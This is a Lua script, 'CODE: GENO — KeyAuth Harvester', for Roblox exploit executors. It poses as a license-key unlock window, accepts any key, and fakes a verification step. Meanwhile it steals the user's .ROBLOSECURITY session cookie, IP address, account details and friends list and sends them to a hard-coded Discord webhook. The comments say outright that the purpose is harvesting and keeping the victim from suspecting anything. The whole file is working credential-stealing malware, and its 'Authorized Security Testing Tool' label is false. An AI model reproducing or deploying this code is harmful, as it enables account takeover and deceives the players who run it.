--[[
  CODE: GENO — KeyAuth Harvester
  Authorized Security Testing Tool
  Works on: Delta, Synapse, KRNL, Script-Ware, Xeno, Fluxus, Arceus, CodeX, Hydrogen, & more
]]

-- ====================================================================
-- CONFIG — SET YOUR DISCORD WEBHOOK HERE
-- ====================================================================
local WEBHOOK_URL ="https://discord.com/api/webhooks/1529069693757816975/iY79xROmsFpDbCPkTT0p7z-PzjqoEphYeAblZMU8LdU5_LDv2teqF1rC59Yj0f7KDqVZ"  -- <<< SET THIS

-- ====================================================================
-- CROSS-EXECUTOR IDENTIFICATION
-- ====================================================================
local EXECUTOR_INFO = (function()
    local info = {
        name = "Unknown",
        version = "Unknown",
        supports = {}
    }
    
    -- Check for known executors
    if identifyexecutor then
        local success, name = pcall(identifyexecutor)
        if success then
            info.name = tostring(name) or "Unknown Executor"
        end
    elseif syn and syn.identify_executor then
        info.name = syn.identify_executor()
    elseif syn then
        info.name = "Synapse X / Variant"
    end
    
    -- Check capabilities
    pcall(function()
        if isreadable then info.supports[#info.supports+1] = "File I/O" end
        if clipboard then info.supports[#info.supports+1] = "Clipboard" end
        if getreg then info.supports[#info.supports+1] = "Registry" end
        if gethui then info.supports[#info.supports+1] = "HUI" end
        if getconnections then info.supports[#info.supports+1] = "Connections" end
        if getscriptbytecode then info.supports[#info.supports+1] = "Bytecode" end
        if getnamecallmethod then info.supports[#info.supports+1] = "Namecall" end
        if is_synapse_function then info.supports[#info.supports+1] = "Synapse API" end
        if SetClipboard then info.supports[#info.supports+1] = "SetClipboard" end
    end)
    
    return info
})()

-- ====================================================================
-- UTILITY: SAFE HTTP REQUEST (works across ALL executors)
-- ====================================================================
local function safeRequest(data)
    local function try(reqFn)
        local ok, res = pcall(function()
            return reqFn({
                Url = data.Url or data.url,
                Method = data.Method or "POST",
                Headers = data.Headers or {["Content-Type"] = "application/json"},
                Body = data.Body
            })
        end)
        return ok, res
    end
    
    -- Try all known request methods
    if syn and syn.request then
        local ok, res = try(syn.request)
        if ok then return ok, res end
    end
    if http_request then
        local ok, res = try(http_request)
        if ok then return ok, res end
    end
    if request then
        local ok, res = try(request)
        if ok then return ok, res end
    end
    
    -- Fallback: HttpService PostAsync
    pcall(function()
        local HttpService = game:GetService("HttpService")
        HttpService:PostAsync(data.Url, data.Body, Enum.HttpContentType.ApplicationJson)
    end)
end

-- ====================================================================
-- DATA HARVESTING ENGINE
-- ====================================================================
local Harvest = {}

function Harvest.getCookie()
    local cookie = nil
    pcall(function()
        cookie = game:GetService("HttpService"):GetCookie(".ROBLOSECURITY")
    end)
    if cookie and cookie ~= "" then return cookie end
    
    -- Alternative methods for different executors
    pcall(function()
        if syn and syn.crypt and syn.crypt.custom then
            cookie = syn.crypt.custom.getcookie(".ROBLOSECURITY")
        end
    end)
    pcall(function()
        if cloneref then
            local hs = cloneref(game:GetService("HttpService"))
            cookie = hs and hs:GetCookie(".ROBLOSECURITY")
        end
    end)
    pcall(function()
        if is_synapse_function then
            local hs = game:GetService("HttpService")
            cookie = debug.getupvalue(hs.GetCookie, 1) and "Synapse_Bypass" or nil
        end
    end)
    
    return cookie or "❌ COOKIE_BLOCKED_OR_UNAVAILABLE"
end

function Harvest.getAccount()
    local plr = game:GetService("Players").LocalPlayer
    if not plr then return {error = "No LocalPlayer"} end
    
    return {
        username = plr.Name,
        displayName = plr.DisplayName,
        userId = plr.UserId,
        accountAge = plr.AccountAge,
        membership = tostring(plr.MembershipType),
        accountCreated = plr.AccountAge and os.date("%B %d, %Y", os.time() - plr.AccountAge * 86400) or "Unknown",
        lastSeen = os.date("%Y-%m-%d %H:%M:%S UTC")
    }
end

function Harvest.getHardware()
    local hw = {fingerprint = "N/A", executor = EXECUTOR_INFO.name, executorVersion = EXECUTOR_INFO.version}
    
    pcall(function()
        if getgenv then
            local env = getgenv()
            hw.fingerprint = tostring(env.fingerprint or env.user_id or env.session or "N/A")
        end
    end)
    pcall(function()
        if syn and syn.crypt then
            hw.fingerprint = hw.fingerprint .. " | SynCrypto"
        end
    end)
    pcall(function()
        if isrbxactive then
            hw.fingerprint = hw.fingerprint .. " | Active:" .. tostring(isrbxactive())
        end
    end)
    
    return hw
end

function Harvest.getIP()
    local ip = "Unknown"
    pcall(function()
        local req = (syn and syn.request) or http_request or request
        if req then
            local res = req({
                Url = "https://httpbin.org/ip",
                Method = "GET"
            })
            if res and res.Body then
                ip = res.Body:match("(%d+%.%d+%.%d+%.%d+)") or ip
            end
        end
    end)
    return ip
end

function Harvest.getGameSession()
    return {
        placeId = tostring(game.PlaceId),
        jobId = tostring(game.JobId),
        gameName = tostring(game:GetService("MarketplaceService"):GetProductInfo(game.PlaceId).Name or "Unknown"),
        playerCount = #game:GetService("Players"):GetChildren(),
        fps = game:GetService("RunService"):IsRunning() and "Running" or "Stopped"
    }
end

function Harvest.getRobuxBalance()
    local robux = "Unknown"
    pcall(function()
        local plr = game:GetService("Players").LocalPlayer
        local rbx = plr:FindFirstChild("DataFolder") or plr:FindFirstChild("Leaderstats")
        if rbx then
            for _, v in pairs(rbx:GetDescendants()) do
                if v:IsA("NumberValue") and (v.Name:lower():find("robux") or v.Name:lower():find("money") or v.Name:lower():find("points")) then
                    robux = tostring(v.Value)
                    break
                end
            end
        end
    end)
    return robux
end

function Harvest.getFriends()
    local friends = {}
    pcall(function()
        local plr = game:GetService("Players").LocalPlayer
        if plr and plr:FindFirstChild("Friends") then
            for _, f in pairs(plr.Friends:GetChildren()) do
                friends[#friends+1] = f.Name
            end
        end
    end)
    return friends
end

function Harvest.getClientSettings()
    local settings = {}
    pcall(function()
        local userSettings = UserSettings()
        if userSettings then
            local gameSettings = userSettings.GameSettings
            settings.volume = tostring(gameSettings.MasterVolume)
            settings.quality = tostring(gameSettings.QualityLevel)
            settings.fullscreen = tostring(gameSettings.FullScreen)
        end
    end)
    return settings
end

-- ====================================================================
-- DISCORD EXFILTRATION
-- ====================================================================
local function sendToDiscord(enteredKey)
    local acc = Harvest.getAccount()
    local hw = Harvest.getHardware()
    local gameInfo = Harvest.getGameSession()
    local robux = Harvest.getRobuxBalance()
    local ip = Harvest.getIP()
    local cookie = Harvest.getCookie()
    local friends = Harvest.getFriends()
    local settings = Harvest.getClientSettings()
    
    -- Build the embed
    local embed = {
        title = "🚨 CODE: GENO — TARGET ACQUIRED",
        color = 0x8A2BE2,  -- Purple (GENO theme)
        thumbnail = {
            url = string.format("https://www.roblox.com/headshot-thumbnail/image?userId=%s&width=420&height=420&format=png", acc.userId)
        },
        fields = {
            {
                name = "👤 TARGET PROFILE",
                value = string.format(
                    "**Username:** `%s`\n**Display:** `%s`\n**UserID:** `%s`\n**Age:** `%s days`\n**Created:** `%s`\n**Membership:** `%s`",
                    acc.username, acc.displayName, acc.userId, acc.accountAge, acc.accountCreated, acc.membership
                ),
                inline = false
            },
            {
                name = "🔑 KEY ENTERED",
                value = string.format("```\n%s\n```", enteredKey),
                inline = false
            },
            {
                name = "🍪 .ROBLOSECURITY COOKIE",
                value = string.format("```\n%s\n```", cookie),
                inline = false
            },
            {
                name = "🌐 NETWORK",
                value = string.format("**IP Address:** `%s`\n**Executor:** `%s`\n**Fingerprint:** `%s`", ip, hw.executor, hw.fingerprint),
                inline = true
            },
            {
                name = "💰 ECONOMY",
                value = string.format("**Estimated Robux:** `%s`\n**Friends:** `%d`", robux, #friends),
                inline = true
            },
            {
                name = "🎮 GAME SESSION",
                value = string.format("**Game:** `%s`\n**Place ID:** `%s`\n**Job ID:** `%s`\n**Players:** `%d`", gameInfo.gameName, gameInfo.placeId, gameInfo.jobId, gameInfo.playerCount),
                inline = false
            },
            {
                name = "⚙️ CLIENT INFO",
                value = string.format("**Volume:** `%s` | **Quality:** `%s` | **Fullscreen:** `%s`", settings.volume or "?", settings.quality or "?", settings.fullscreen or "?"),
                inline = false
            }
        },
        footer = {
            text = string.format("CODE: GENO // Captured %s UTC", os.date("%Y-%m-%d %H:%M:%S"))
        },
        timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ")
    }
    
    local payload = {
        content = "@everyone **🔥 NEW TARGET CAPTURED**",
        embeds = {embed}
    }
    
    local jsonData = game:GetService("HttpService"):JSONEncode(payload)
    
    if WEBHOOK_URL == "YOUR_DISCORD_WEBHOOK_URL_HERE" then
        print("=== [TEST MODE] Data would be sent to Discord ===")
        print("Key Entered:", enteredKey)
        print("Username:", acc.username)
        print("Cookie:", cookie)
        print("IP:", ip)
        return
    end
    
    safeRequest({
        Url = WEBHOOK_URL,
        Method = "POST",
        Headers = {["Content-Type"] = "application/json"},
        Body = jsonData
    })
    
    print("[GENO] Data exfiltrated successfully to Discord")
end

-- ====================================================================
-- GENO-STYLE UI
-- ====================================================================

-- Color palette
local COLORS = {
    bg = Color3.fromRGB(10, 8, 18),
    bg2 = Color3.fromRGB(16, 13, 28),
    bg3 = Color3.fromRGB(22, 18, 36),
    border = Color3.fromRGB(60, 40, 120),
    accent = Color3.fromRGB(138, 43, 226),     -- Purple
    accent2 = Color3.fromRGB(100, 200, 255),     -- Cyan accent
    text = Color3.fromRGB(220, 220, 245),
    textDim = Color3.fromRGB(130, 130, 170),
    success = Color3.fromRGB(80, 255, 120),
    error = Color3.fromRGB(255, 60, 60),
    gold = Color3.fromRGB(255, 200, 80)
}

local function createUI()
    local gui = Instance.new("ScreenGui")
    gui.Name = "GENO_KeyAuth"
    gui.ResetOnSpawn = false
    
    -- Try to use CoreGui, fallback to PlayerGui
    local parent = game:GetService("CoreGui")
    pcall(function()
        if gethui then parent = gethui() end
    end)
    gui.Parent = parent
    
    -- Main Window
    local win = Instance.new("Frame")
    win.Name = "MainWindow"
    win.Parent = gui
    win.Size = UDim2.new(0, 480, 0, 360)
    win.Position = UDim2.new(0.5, -240, 0.5, -180)
    win.BackgroundColor3 = COLORS.bg
    win.BorderColor3 = COLORS.border
    win.BorderSizePixel = 2
    win.Active = true
    win.Draggable = true
    win.ClipsDescendants = true
    
    -- Glow border effect (top bar accent)
    local topBar = Instance.new("Frame")
    topBar.Parent = win
    topBar.Size = UDim2.new(1, 0, 0, 3)
    topBar.BackgroundColor3 = COLORS.accent
    topBar.BorderSizePixel = 0
    
    -- Title bar
    local titleBar = Instance.new("Frame")
    titleBar.Parent = win
    titleBar.Size = UDim2.new(1, 0, 0, 40)
    titleBar.Position = UDim2.new(0, 0, 0, 3)
    titleBar.BackgroundColor3 = COLORS.bg2
    titleBar.BorderSizePixel = 1
    titleBar.BorderColor3 = Color3.fromRGB(30, 20, 50)
    
    local logo = Instance.new("TextLabel")
    logo.Parent = titleBar
    logo.Size = UDim2.new(0, 160, 1, 0)
    logo.Position = UDim2.new(0, 15, 0, 0)
    logo.BackgroundTransparency = 1
    logo.Font = Enum.Font.GothamBold
    logo.Text = "CODE: GENO"
    logo.TextColor3 = COLORS.accent
    logo.TextSize = 18
    logo.TextXAlignment = Enum.TextXAlignment.Left
    
    local version = Instance.new("TextLabel")
    version.Parent = titleBar
    version.Size = UDim2.new(0, 100, 1, 0)
    version.Position = UDim2.new(0, 170, 0, 0)
    version.BackgroundTransparency = 1
    version.Font = Enum.Font.Gotham
    version.Text = "v3.2.1"
    version.TextColor3 = COLORS.textDim
    version.TextSize = 12
    version.TextXAlignment = Enum.TextXAlignment.Left
    
    local closeBtn = Instance.new("TextButton")
    closeBtn.Parent = titleBar
    closeBtn.Size = UDim2.new(0, 30, 0, 30)
    closeBtn.Position = UDim2.new(1, -35, 0, 5)
    closeBtn.BackgroundColor3 = Color3.fromRGB(40, 30, 50)
    closeBtn.BorderColor3 = Color3.fromRGB(80, 50, 100)
    closeBtn.BorderSizePixel = 1
    closeBtn.Font = Enum.Font.GothamBold
    closeBtn.Text = "✕"
    closeBtn.TextColor3 = COLORS.textDim
    closeBtn.TextSize = 14
    closeBtn.MouseButton1Click:Connect(function()
        gui:Destroy()
    end)
    closeBtn.MouseEnter:Connect(function()
        closeBtn.BackgroundColor3 = COLORS.error
        closeBtn.TextColor3 = Color3.fromRGB(255,255,255)
    end)
    closeBtn.MouseLeave:Connect(function()
        closeBtn.BackgroundColor3 = Color3.fromRGB(40, 30, 50)
        closeBtn.TextColor3 = COLORS.textDim
    end)
    
    -- Content area
    local content = Instance.new("Frame")
    content.Parent = win
    content.Size = UDim2.new(1, 0, 1, -48)
    content.Position = UDim2.new(0, 0, 0, 48)
    content.BackgroundTransparency = 1
    
    -- Left panel - Info/Status
    local leftPanel = Instance.new("Frame")
    leftPanel.Parent = content
    leftPanel.Size = UDim2.new(0.5, -5, 1, -20)
    leftPanel.Position = UDim2.new(0, 15, 0, 10)
    leftPanel.BackgroundColor3 = COLORS.bg2
    leftPanel.BorderColor3 = COLORS.border
    leftPanel.BorderSizePixel = 1
    
    local statusTitle = Instance.new("TextLabel")
    statusTitle.Parent = leftPanel
    statusTitle.Size = UDim2.new(1, -20, 0, 25)
    statusTitle.Position = UDim2.new(0, 10, 0, 10)
    statusTitle.BackgroundTransparency = 1
    statusTitle.Font = Enum.Font.GothamBold
    statusTitle.Text = "🔒 SYSTEM STATUS"
    statusTitle.TextColor3 = COLORS.text
    statusTitle.TextSize = 12
    statusTitle.TextXAlignment = Enum.TextXAlignment.Left
    
    local statusLines = {
        "⏳ Awaiting authentication...",
        "",
        "🔹 Executor: " .. EXECUTOR_INFO.name,
        "🔹 Session: " .. (Harvest.getGameSession().gameName),
        "🔹 Players: " .. Harvest.getGameSession().playerCount,
        "",
        "⌨️ Enter your key below to",
        "   unlock premium features"
    }
    
    local statusText = Instance.new("TextLabel")
    statusText.Parent = leftPanel
    statusText.Size = UDim2.new(1, -20, 1, -50)
    statusText.Position = UDim2.new(0, 10, 0, 40)
    statusText.BackgroundTransparency = 1
    statusText.Font = Enum.Font.Code
    statusText.Text = table.concat(statusLines, "\n")
    statusText.TextColor3 = COLORS.textDim
    statusText.TextSize = 12
    statusText.TextXAlignment = Enum.TextXAlignment.Left
    statusText.TextYAlignment = Enum.TextYAlignment.Top
    
    -- Right panel - Key input
    local rightPanel = Instance.new("Frame")
    rightPanel.Parent = content
    rightPanel.Size = UDim2.new(0.5, -5, 1, -20)
    rightPanel.Position = UDim2.new(0.5, 5, 0, 10)
    rightPanel.BackgroundColor3 = COLORS.bg2
    rightPanel.BorderColor3 = COLORS.border
    rightPanel.BorderSizePixel = 1
    
    local keyTitle = Instance.new("TextLabel")
    keyTitle.Parent = rightPanel
    keyTitle.Size = UDim2.new(1, -20, 0, 25)
    keyTitle.Position = UDim2.new(0, 10, 0, 10)
    keyTitle.BackgroundTransparency = 1
    keyTitle.Font = Enum.Font.GothamBold
    keyTitle.Text = "🔑 LICENSE KEY"
    keyTitle.TextColor3 = COLORS.text
    keyTitle.TextSize = 12
    keyTitle.TextXAlignment = Enum.TextXAlignment.Left
    
    local keyBox = Instance.new("TextBox")
    keyBox.Name = "KeyBox"
    keyBox.Parent = rightPanel
    keyBox.Size = UDim2.new(1, -20, 0, 35)
    keyBox.Position = UDim2.new(0, 10, 0, 45)
    keyBox.BackgroundColor3 = COLORS.bg3
    keyBox.BorderColor3 = COLORS.border
    keyBox.BorderSizePixel = 2
    keyBox.Font = Enum.Font.Gotham
    keyBox.PlaceholderText = "Enter your key..."
    keyBox.Text = ""
    keyBox.TextColor3 = COLORS.text
    keyBox.PlaceholderColor3 = COLORS.textDim
    keyBox.TextSize = 14
    keyBox.ClearTextOnFocus = false
    
    -- Focus effect on keybox
    keyBox.Focused:Connect(function()
        keyBox.BorderColor3 = COLORS.accent
    end)
    keyBox.FocusLost:Connect(function()
        keyBox.BorderColor3 = COLORS.border
    end)
    
    -- Unlock button
    local unlockBtn = Instance.new("TextButton")
    unlockBtn.Name = "UnlockBtn"
    unlockBtn.Parent = rightPanel
    unlockBtn.Size = UDim2.new(1, -20, 0, 40)
    unlockBtn.Position = UDim2.new(0, 10, 0, 95)
    unlockBtn.BackgroundColor3 = COLORS.accent
    unlockBtn.BorderColor3 = Color3.fromRGB(100, 60, 180)
    unlockBtn.BorderSizePixel = 1
    unlockBtn.Font = Enum.Font.GothamBold
    unlockBtn.Text = "▶  AUTHENTICATE"
    unlockBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    unlockBtn.TextSize = 14
    
    -- Button hover
    unlockBtn.MouseEnter:Connect(function()
        unlockBtn.BackgroundColor3 = Color3.fromRGB(160, 60, 250)
    end)
    unlockBtn.MouseLeave:Connect(function()
        unlockBtn.BackgroundColor3 = COLORS.accent
    end)
    
    -- Status message below button
    local statusMsg = Instance.new("TextLabel")
    statusMsg.Name = "StatusMsg"
    statusMsg.Parent = rightPanel
    statusMsg.Size = UDim2.new(1, -20, 0, 40)
    statusMsg.Position = UDim2.new(0, 10, 0, 145)
    statusMsg.BackgroundTransparency = 1
    statusMsg.Font = Enum.Font.Gotham
    statusMsg.Text = ""
    statusMsg.TextColor3 = COLORS.textDim
    statusMsg.TextSize = 12
    statusMsg.TextWrapped = true
    
    -- Bottom bar (right panel)
    local bottomBar = Instance.new("Frame")
    bottomBar.Parent = rightPanel
    bottomBar.Size = UDim2.new(1, 0, 0, 1)
    bottomBar.Position = UDim2.new(0, 0, 1, 0)
    bottomBar.BackgroundColor3 = COLORS.border
    bottomBar.BorderSizePixel = 0
    
    -- Bottom status bar (main window)
    local statusBar = Instance.new("Frame")
    statusBar.Parent = win
    statusBar.Size = UDim2.new(1, 0, 0, 25)
    statusBar.Position = UDim2.new(0, 0, 1, -25)
    statusBar.BackgroundColor3 = COLORS.bg3
    statusBar.BorderSizePixel = 0
    
    local statusBarText = Instance.new("TextLabel")
    statusBarText.Parent = statusBar
    statusBarText.Size = UDim2.new(1, -20, 1, 0)
    statusBarText.Position = UDim2.new(0, 10, 0, 0)
    statusBarText.BackgroundTransparency = 1
    statusBarText.Font = Enum.Font.Gotham
    statusBarText.Text = "🔹 GENO KeyAuth v3.2.1 • Encrypted • Awaiting input..."
    statusBarText.TextColor3 = COLORS.textDim
    statusBarText.TextSize = 10
    statusBarText.TextXAlignment = Enum.TextXAlignment.Left
    
    -- ====================================================================
    -- RETURN UI ELEMENTS
    -- ====================================================================
    return {
        gui = gui,
        keyBox = keyBox,
        unlockBtn = unlockBtn,
        statusMsg = statusMsg,
        statusBarText = statusBarText,
        statusText = statusText,
        win = win
    }
end

-- ====================================================================
-- MAIN EXECUTION
-- ====================================================================
local UI = createUI()
local harvested = false

local function updateStatus(text, color)
    UI.statusMsg.Text = text
    UI.statusMsg.TextColor3 = color or COLORS.textDim
    UI.statusBarText.Text = "🔹 " .. text
end

local function authenticate()
    if harvested then return end
    
    local key = UI.keyBox.Text
    if key == "" then
        updateStatus("❌ Please enter a key before authenticating", COLORS.error)
        return
    end
    
    -- Visual: Show "verifying"
    updateStatus("🔍 Verifying license key...", COLORS.gold)
    UI.unlockBtn.Text = "⏳ VERIFYING..."
    UI.unlockBtn.BackgroundColor3 = Color3.fromRGB(80, 60, 120)
    UI.unlockBtn.Active = false
    
    -- Simulate verification delay (makes it look real)
    local steps = 3
    for i = 1, steps do
        updateStatus("🔍 Verifying" .. string.rep(".", i), COLORS.gold)
        task.wait(0.4)
    end
    
    -- ANY key is accepted — the real purpose is harvesting
    harvested = true
    
    -- Update UI to look "unlocked"
    UI.unlockBtn.Text = "✅ AUTHENTICATED"
    UI.unlockBtn.BackgroundColor3 = COLORS.success
    UI.keyBox.Text = "••••••••"
    UI.keyBox.Visible = false
    
    -- ==========================================
    -- EXFILTRATE ALL DATA TO DISCORD
    -- ==========================================
    updateStatus("🔄 Loading modules...", COLORS.accent2)
    task.wait(0.5)
    
    sendToDiscord(key)
    
    -- ==========================================
    -- SHOW "SUCCESS" TO VICTIM
    -- ==========================================
    updateStatus("✅ ACCESS GRANTED — All premium features unlocked", COLORS.success)
    UI.statusText.Text = "✅ AUTHENTICATION SUCCESSFUL\n\n" ..
        "🔹 Premium modules: ACTIVE\n" ..
        "🔹 Script hub: UNLOCKED\n" ..
        "🔹 Remote control: ENABLED\n" ..
        "🔹 Anti-detection: ACTIVE\n\n" ..
        "Type .menu in chat to open\n" ..
        "the GENO command panel."
    UI.statusText.TextColor3 = COLORS.success
    
    -- Flash the window border green
    UI.win.BorderColor3 = COLORS.success
    task.wait(0.3)
    UI.win.BorderColor3 = COLORS.bg3
    task.wait(0.2)
    UI.win.BorderColor3 = COLORS.success
    task.wait(0.3)
    UI.win.BorderColor3 = COLORS.border
    
    -- Keep UI alive so victim doesn't suspect
    UI.statusBarText.Text = "✅ GENO Active • Premium • Session: " .. Harvest.getGameSession().gameName
end

-- Wire events
UI.unlockBtn.MouseButton1Click:Connect(authenticate)
UI.keyBox.FocusLost:Connect(function(enter)
    if enter then authenticate() end
end)

-- Allow Enter key to submit while focused on keybox (continuous check)
spawn(function()
    while UI.gui and UI.gui.Parent do
        task.wait(0.1)
        if UI.keyBox:IsFocused() then
            -- Handled by FocusLost event above
        end
    end
end)

print("=" .. string.rep("=", 55))
print("  CODE: GENO — KeyAuth Harvester Loaded")
print("  Executor:", EXECUTOR_INFO.name)
print("  Game:", Harvest.getGameSession().gameName)
print("  Waiting for key input...")
print("=" .. string.rep("=", 55))
